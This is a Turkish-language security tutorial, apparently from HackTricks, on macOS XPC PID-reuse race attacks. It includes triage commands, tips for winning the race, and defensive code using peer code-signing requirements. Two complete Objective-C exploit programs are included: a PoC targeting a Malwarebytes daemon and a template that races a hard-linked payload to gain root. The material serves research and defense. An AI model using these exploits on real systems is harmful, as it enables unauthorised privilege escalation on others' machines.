# <span class="translation-source-anchor" id="macos-pid-reuse"></span>macOS PID Yeniden Kullanımı

{{#include ../../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pid-reuse"></span>PID Yeniden Kullanımı

Bir macOS **XPC hizmeti** , çağıranı alınan mesaja bağlı kimlik bilgilerini kullanmak yerine **PID** değerini çözümleyerek doğruladığında PID yeniden kullanım saldırısına karşı savunmasız olabilir. Uygulamada kullanılan yöntem, PID ad alanının başa dönmesini beklemek değildir: saldırgan bir XPC isteği gönderir ve hemen **`posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ)`** çağrısını `POSIX_SPAWN_SETEXEC` ile yapar, saldırganın işlem imajını, **PID'yi korurken izin verilen bir ikili dosyayla** değiştirir.<sup>[[1]](#references)[[2]](#references)</sup>

Sunucu isteği kuyruktan çıkardıktan sonra kod imzası, yetki, yol veya üst işlem denetimleri için bu sayısal PID'yi canlı bir işleme çözümlerse, mesajı gönderen işlem yerine onun yerini alan ikili dosyayı görür. `POSIX_SPAWN_START_SUSPENDED`, sunucu denetimi yaparken güvenilir yedek işlemi canlı ve kararlı tutar.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="what-is-actually-raced"></span>Aslında ne yarışa giriyor

Savunmasız sıra, basitçe “PID'ler tekrarlanabilir” durumu değil, bir **mesaj kimliği TOCTOU yarışıdır**:<sup>[[1]](#references)[[2]](#references)</sup>

1. Saldırgan işlem bir XPC bağlantısı kurar veya bağlantıyı sürdürür ve ayrıcalıklı isteği kuyruğa ekler.
2. Hizmet, bağlantının PID'sini bir `SecCodeRef` değerine veya başka bir işlem nesnesine dönüştürmeden önce saldırgan, `POSIX_SPAWN_SETEXEC` kullanarak aynı işlemi onaylı bir yürütülebilir dosyayla değiştirir.
3. Hizmet, o anda PID'ye bağlı olan onaylı imajı doğrular, ardından önceden kuyruğa alınmış ve saldırganın kontrolündeki isteği işler.

Yetkilendirme veri akışındaki PID köprüleri şüphelidir: `-[NSXPCConnection processIdentifier]`, `xpc_connection_get_pid` veya `audit_token_to_pid` çağrısının ardından `SecCodeCopyGuestWithAttributes`/`kSecGuestAttributePid`, `proc_pidpath`, `NSRunningApplication(processIdentifier:)` veya özel bir imza doğrulayıcı. Yalnızca günlük kaydı için kullanılan bir PID yeterli değildir; izin verme/engelleme kararını etkileyip etkilemediğini doğrulayın. Hata yollarını da inceleyin: önce denetim belirteciyle arama yapıp başarısız olunca **PID'ye geri dönmek** aynı yarışı yeniden ortaya çıkarır. Bu geri dönüş örüntüsü, Intego'nun ayrıcalıklı XPC hizmetlerini inceleyen 2026 tarihli bir analizde görülmüştür.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="fast-static-and-dynamic-triage"></span>Hızlı statik ve dinamik ön inceleme

Bağlantı işleyicisinden başlayın ve PID üreten her çağrıyı kod imzası, yetki, yürütülebilir dosya yolu veya sürüm denetimlerine kadar izleyin. Bu komutlar, incelenen bir yardımcı program için hızlı bir ilk tarama sağlar; sembolleri çıkarılmış ikili dosyalarda bile içe aktarılan semboller, Objective-C seçicileri veya tanılama dizeleri genellikle görünür:<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
BIN="/path/to/privileged/helper"
nm -um "$BIN" 2>/dev/null | rg 'xpc_connection_get_pid|SecCodeCopyGuestWithAttributes'
otool -ov "$BIN" 2>/dev/null | rg 'processIdentifier|auditToken|setCodeSigningRequirement'
strings -a "$BIN" | rg -i 'guest.*pid|signature.*pid|process identifier|audit token|peer.*requirement'
```

Kontrollü bir test sırasında hem PID kaynağına hem de doğrulayıcısına kesme noktası koyun veya bunlara kanca ekleyin. `xpc_connection_get_pid` veya `-processIdentifier` çağrısının yakalanması yalnızca bir ipucudur; işe yarar kanıt, istek alındıktan sonra **aynı tam sayının** daha sonra aranmasıdır. Frida ayrıca uygulamaya özgü doğrulayıcıya ve ayrıcalıklı seçiciye kanca ekleyerek PID yarışını kazandığında seçicinin çalışıp çalışmadığını ölçebilir.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="exploit-example"></span>İstismar örneği

**`shouldAcceptNewConnection`** işlevini veya onun çağırdığı bir işlevin **şunu çağırdığını** bulursanız **`processIdentifier`** ve **`auditToken`** çağrısı yapmadığını. Bu, büyük olasılıkla denetim belirtecini değil **işlem PID'sini doğruladığı** anlamına gelir.\
Örneğin, referanstan alınan şu görseldeki gibi:<sup>[[1]](#references)</sup>

<figure><img src="../../../../../../images/image (306).png" alt="https://wojciechregula.blog/images/2020/04/pid.png"><figcaption></figcaption></figure>

İstismarın iki bölümünü görmek için bu örnek istismarı inceleyin (yine referanstan alınmıştır):<sup>[[1]](#references)</sup>

- Birkaç fork oluşturan **bir bölüm**
- **Her fork** , mesajı gönderdikten hemen sonra **`posix_spawn`** işlevini yürütürken **yükü** XPC servisine **gönderir** .

> [!CAUTION]
> Bir Objective-C sürecinden `fork()` ile yarışırken, istismarı `OBJC_DISABLE_INITIALIZE_FORK_SAFETY=YES` dışa aktarılmış olarak başlatın veya `__objc_fork_ok` işaretçisini ekleyin:
>
> ```objectivec
> asm(".section __DATA,__objc_fork_ok\n"
> "empty:\n"
> ".no_dead_strip empty\n");
> ```

{{#tabs}}
{{#tab name="NSTasks"}}
RC istismarı için alt süreçleri başlatırken **`NSTasks`** ve argüman kullanan ilk seçenek

```objectivec
// Code from https://wojciechregula.blog/post/learn-xpc-exploitation-part-2-say-no-to-the-pid/
// gcc -framework Foundation expl.m -o expl

#import <Foundation/Foundation.h>
#include <spawn.h>
#include <sys/stat.h>

#define RACE_COUNT 32
#define MACH_SERVICE @"com.malwarebytes.mbam.rtprotection.daemon"
#define BINARY "/Library/Application Support/Malwarebytes/MBAM/Engine.bundle/Contents/PlugIns/RTProtectionDaemon.app/Contents/MacOS/RTProtectionDaemon"

// allow fork() between exec()
asm(".section __DATA,__objc_fork_ok\n"
"empty:\n"
".no_dead_strip empty\n");

extern char **environ;

// defining necessary protocols
@protocol ProtectionService
- (void)startDatabaseUpdate;
- (void)restoreApplicationLauncherWithCompletion:(void (^)(BOOL))arg1;
- (void)uninstallProduct;
- (void)installProductUpdate;
- (void)startProductUpdateWith:(NSUUID *)arg1 forceInstall:(BOOL)arg2;
- (void)buildPurchaseSiteURLWithCompletion:(void (^)(long long, NSString *))arg1;
- (void)triggerLicenseRelatedChecks;
- (void)buildRenewalLinkWith:(NSUUID *)arg1 completion:(void (^)(long long, NSString *))arg2;
- (void)cancelTrialWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)startTrialWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)unredeemLicenseKeyWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)applyLicenseWith:(NSUUID *)arg1 key:(NSString *)arg2 completion:(void (^)(long long))arg3;
- (void)controlProtectionWithRawFeatures:(long long)arg1 rawOperation:(long long)arg2;
- (void)restartOS;
- (void)resumeScanJob;
- (void)pauseScanJob;
- (void)stopScanJob;
- (void)startScanJob;
- (void)disposeOperationBy:(NSUUID *)arg1;
- (void)subscribeTo:(long long)arg1;
- (void)pingWithTag:(NSUUID *)arg1 completion:(void (^)(NSUUID *, long long))arg2;
@end

void child() {

    // send the XPC messages
    NSXPCInterface *remoteInterface = [NSXPCInterface interfaceWithProtocol:@protocol(ProtectionService)];
    NSXPCConnection *xpcConnection = [[NSXPCConnection alloc] initWithMachServiceName:MACH_SERVICE options:NSXPCConnectionPrivileged];
    xpcConnection.remoteObjectInterface = remoteInterface;

    [xpcConnection resume];
    [xpcConnection.remoteObjectProxy restartOS];

    char target_binary[] = BINARY;
    char *target_argv[] = {target_binary, NULL};
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    short flags;
    posix_spawnattr_getflags(&attr, &flags);
    flags |= (POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED);
    posix_spawnattr_setflags(&attr, flags);
    posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ);
}

bool create_nstasks() {

    NSString *exec = [[NSBundle mainBundle] executablePath];
    NSTask *processes[RACE_COUNT];

    for (int i = 0; i < RACE_COUNT; i++) {
        processes[i] = [NSTask launchedTaskWithLaunchPath:exec arguments:@[ @"imanstask" ]];
    }

    int i = 0;
    struct timespec ts = {
        .tv_sec = 0,
        .tv_nsec = 500 * 1000000,
    };

    nanosleep(&ts, NULL);
    if (++i > 4) {
        for (int i = 0; i < RACE_COUNT; i++) {
            [processes[i] terminate];
        }
        return false;
    }

    return true;
}

int main(int argc, const char * argv[]) {

    if(argc > 1) {
        // called from the NSTasks
        child();

    } else {
        NSLog(@"Starting the race");
        create_nstasks();
    }

    return 0;
}
```

{{#endtab}}

{{#tab name="fork"}}
Bu örnekte, **PID yarış koşulundan yararlanacak alt süreçleri** başlatmak için ham bir **`fork`** kullanılıyor ve ardından **hard link aracılığıyla başka bir yarış koşulundan** yararlanılıyor:

```objectivec
// export OBJC_DISABLE_INITIALIZE_FORK_SAFETY=YES
// gcc -framework Foundation expl.m -o expl

#include <Foundation/Foundation.h>
#include <spawn.h>
#include <pthread.h>

// TODO: CHANGE PROTOCOL AND FUNCTIONS
@protocol HelperProtocol
- (void)DoSomething:(void (^)(_Bool))arg1;
@end

// Global flag to track exploitation status
bool pwned = false;

/**
 * Continuously overwrite the contents of the 'hard_link' file in a race condition to make the
 * XPC service verify the legit binary and then execute as root out payload.
 */
void *check_race(void *arg) {
    while(!pwned) {
        // Overwrite with contents of the legit binary
        system("cat ./legit_bin > hard_link");
        usleep(50000);

        // Overwrite with contents of the payload to execute
        // TODO: COMPILE YOUR OWN PAYLOAD BIN
        system("cat ./payload > hard_link");
        usleep(50000);
    }
    return NULL;
}

void child_xpc_pid_rc_abuse(){
    // TODO: INDICATE A VALID BIN TO BYPASS SIGN VERIFICATION
    #define kValid "./Legit Updater.app/Contents/MacOS/Legit"
    extern char **environ;

    // Connect with XPC service
    // TODO: CHANGE THE ID OF THE XPC TO EXPLOIT
    NSString*  service_name = @"com.example.Helper";
    NSXPCConnection* connection = [[NSXPCConnection alloc] initWithMachServiceName:service_name options:0x1000];
    // TODO: CNAGE THE PROTOCOL NAME
    NSXPCInterface* interface = [NSXPCInterface interfaceWithProtocol:@protocol(HelperProtocol)];
    [connection setRemoteObjectInterface:interface];
    [connection resume];

    id obj = [connection remoteObjectProxyWithErrorHandler:^(NSError* error) {
        NSLog(@"[-] Something went wrong");
        NSLog(@"[-] Error: %@", error);
    }];

    NSLog(@"obj: %@", obj);
    NSLog(@"conn: %@", connection);

    // Call vulenrable XPC function
    // TODO: CHANGE NAME OF FUNCTION TO CALL
    [obj DoSomething:^(_Bool b){
        NSLog(@"Response, %hdd", b);
    }];

    // Change current process to the legit binary suspended
    char target_binary[] = kValid;
    char *target_argv[] = {target_binary, NULL};
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    short flags;
    posix_spawnattr_getflags(&attr, &flags);
    flags |= (POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED);
    posix_spawnattr_setflags(&attr, flags);
    posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ);
}

/**
 * Function to perform the PID race condition using children calling the XPC exploit.
 */
void xpc_pid_rc_abuse() {
    #define RACE_COUNT 1
    extern char **environ;
    int pids[RACE_COUNT];

    // Fork child processes to exploit
    for (int i = 0; i < RACE_COUNT; i++) {
        int pid = fork();
        if (pid == 0) {  // If a child process
            child_xpc_pid_rc_abuse();
        }
        printf("forked %d\n", pid);
        pids[i] = pid;
    }

    // Wait for children to finish their tasks
    sleep(3);

    // Terminate child processes
    for (int i = 0; i < RACE_COUNT; i++) {
        if (pids[i]) {
            kill(pids[i], 9);
        }
    }
}

int main(int argc, const char * argv[]) {
    // Create and set execution rights to 'hard_link' file
    system("touch hard_link");
    system("chmod +x hard_link");

    // Create thread to exploit sign verification RC
    pthread_t thread;
    pthread_create(&thread, NULL, check_race, NULL);

    while(!pwned) {
        // Try creating 'download' directory, ignore errors
        system("mkdir download 2>/dev/null");

        // Create a hardlink
        // TODO: CHANGE NAME OF FILE FOR SIGN VERIF RC
        system("ln hard_link download/legit_bin");

        xpc_pid_rc_abuse();
        usleep(10000);

        // The payload will generate this file if exploitation is successful
        if (access("/tmp/pwned", F_OK ) == 0) {
            pwned = true;
        }
    }

    return 0;
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="making-the-race-reproducible"></span>Yarışı yeniden üretilebilir hâle getirme

Aşağıdaki ayar noktaları, çalışan PID yeniden kullanım istismarlarında ve son dönem ayrıcalıklı yardımcı program testlerinde tekrar tekrar karşımıza çıkar:<sup>[[1]](#references)[[3]](#references)</sup>

- İsteği gönderin ve hemen `posix_spawn` çağrısı yapın; yanıtı **beklemeyin** . Sunucu, görüntü değişikliğinden sonra PID araması yaparken isteğin zaten kuyruğa alınmış olması gerekir.
- `POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED` seçeneklerini birlikte kullanın. İlk bayrak yarışan sürecin PID'sini korur; ikincisi, doğrulama öncesinde geçerli hedefin çıkmasını veya durum değiştirmesini önler.
- Ömrü kısa birkaç yarışmacı kullanın ve bağlantı/istek/exec dizisinin tamamını yeniden deneyin. En uygun sayı hedefe bağlıdır; aşırı sayıda alt süreç servisi yavaşlatabilir ve zaman aralığını daha da kötüleştirebilir.
- Değiştirilen yürütülebilir dosya, sunucunun **tüm** gereksinimlerini karşılamalıdır. Mümkünse meşru istemci ikilisini yeniden kullanın ve önce `codesign -d -r- "/path/to/client.app"` ile belirlenmiş gereksinimini kontrol edin.
- Önce zararsız bir dışa aktarılmış seçiciyi veya salt okunur bir yöntemi çağırın. Böylece kimlik doğrulamasını kazanmak ile daha sonraki ayrıcalıklı bir temel öğeden başarıyla yararlanmak birbirinden ayrılır.

## <span class="translation-source-anchor" id="avoiding-the-pid-bridge"></span>PID köprüsünden kaçınma

macOS 13 ve sonraki sürümlerde Foundation, `-[NSXPCConnection setCodeSigningRequirement:]` yöntemini sunar. Eş gereksinimini tam olarak bir kez ayarlayın ve `resume` çağrısından **önce** ; hatalı biçimlendirilmiş gereksinim dizeleri bir istisnaya (veya Swift'te fatal hataya) yol açar ve gereksinimi karşılamayan bir eşten gelen ileti bağlantıyı geçersiz kılar. Bu, uygulama kodunun PID çözümlemesi yapmasına gerek kalmadan XPC'nin eşin kod kimliğini doğrulamasını sağlar.<sup>[[6]](#references)</sup>

```objectivec
- (BOOL)listener:(NSXPCListener *)l shouldAcceptNewConnection:(NSXPCConnection *)c {
    @try {
        NSString *req = @"anchor apple generic and identifier \"com.example.client\" "
                         @"and certificate leaf[subject.OU] = \"TEAMID\"";
        [c setCodeSigningRequirement:req];
    } @catch (NSException *e) {
        return NO;
    }
    c.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(Helper)];
    c.exportedObject = self;
    [c resume];
    return YES;
}
```

macOS 26 ve sonraki sürümlerdeki modern düşük seviyeli dinleyici API'si için `xpc_listener_set_peer_requirement`, dinleyici etkin değilken doğrulanmış bir `xpc_peer_requirement_t` uygular. XPC, bu gereksinimi karşılamayan istekleri düşürür; dinleyiciden oluşturulan eş oturumları bu gereksinimi devral**maz** . Bu nedenle, ayrıcalıklı işlemleri yetkilendirirken bu oturumlara da uygun bir oturum gereksinimi uygulayın.<sup>[[7]](#references)</sup>

> [!WARNING]
> Gerçek `SecCode` araması için bir denetim belirtecini kopyalayıp ardından PID'ye dönüştürerek bunu “düzeltmeye” çalışmayın. Yetkilendirme kararı boyunca denetim belirtecinden türetilen kimliği koruyun veya baştan sona bir XPC eş gereksinimi API'si kullanın.<sup>[[2]](#references)[[6]](#references)</sup> Bağlantı genelindeki denetim belirteci API'lerinin ayrıca farklı bir yarış durumu sınıfı vardır, [macOS xpc_connection_get_audit_token saldırısı](macos-xpc_connection_get_audit_token-attack.md) başlığı altında ele alınmıştır.

## <span class="translation-source-anchor" id="other-examples"></span>Diğer örnekler

- [**Intego X9: macOS antivirüsünüz neden PID'lere güvenmemeli**](https://blog.quarkslab.com/intego_lpe_macos_2.html) - istemcileri PID ile doğrulayan bir antivirüsün ayrıcalıklı yardımcısına karşı LPE.<sup>[[3]](#references)</sup>
- [**macOS'ta ayrıcalık yükseltmek için GOG Galaxy XPC hizmetinden yararlanma**](https://www.ibm.com/think/x-force/exploiting-gog-galaxy-xpc-service-privilege-escalation-macos)<sup>[[4]](#references)</sup>
- [**Rootpipe Reborn (Bölüm II)**](https://objective-see.org/blog/blog_0x41.html)<sup>[[5]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [XPC istismarını öğrenin - Bölüm 2: PID'e hayır deyin!](https://wojciechregula.blog/post/learn-xpc-exploitation-part-2-say-no-to-the-pid/)
- [2] [PID'ye Güvenmeyin! Basit bir mantık hatasının öyküleri ve nerede bulunacağı - Samuel Groß (WarCon 2018)](https://saelo.github.io/presentations/warcon18_dont_trust_the_pid.pdf)
- [3] [Intego X9: macOS antivirüsünüz neden PID'lere güvenmemeli](https://blog.quarkslab.com/intego_lpe_macos_2.html)
- [4] [macOS'ta ayrıcalık yükseltmek için GOG Galaxy XPC hizmetinden yararlanma](https://www.ibm.com/think/x-force/exploiting-gog-galaxy-xpc-service-privilege-escalation-macos)
- [5] [Rootpipe Reborn (Bölüm II)](https://objective-see.org/blog/blog_0x41.html)
- [6] [Apple Geliştirici — `NSXPCConnection.setCodeSigningRequirement`](https://developer.apple.com/documentation/foundation/nsxpcconnection/setcodesigningrequirement(_:))
- [7] [Apple Geliştirici — `xpc_listener_set_peer_requirement`](https://developer.apple.com/documentation/xpc/xpc_listener_set_peer_requirement)

{{#include ../../../../../../banners/hacktricks-training.md}}
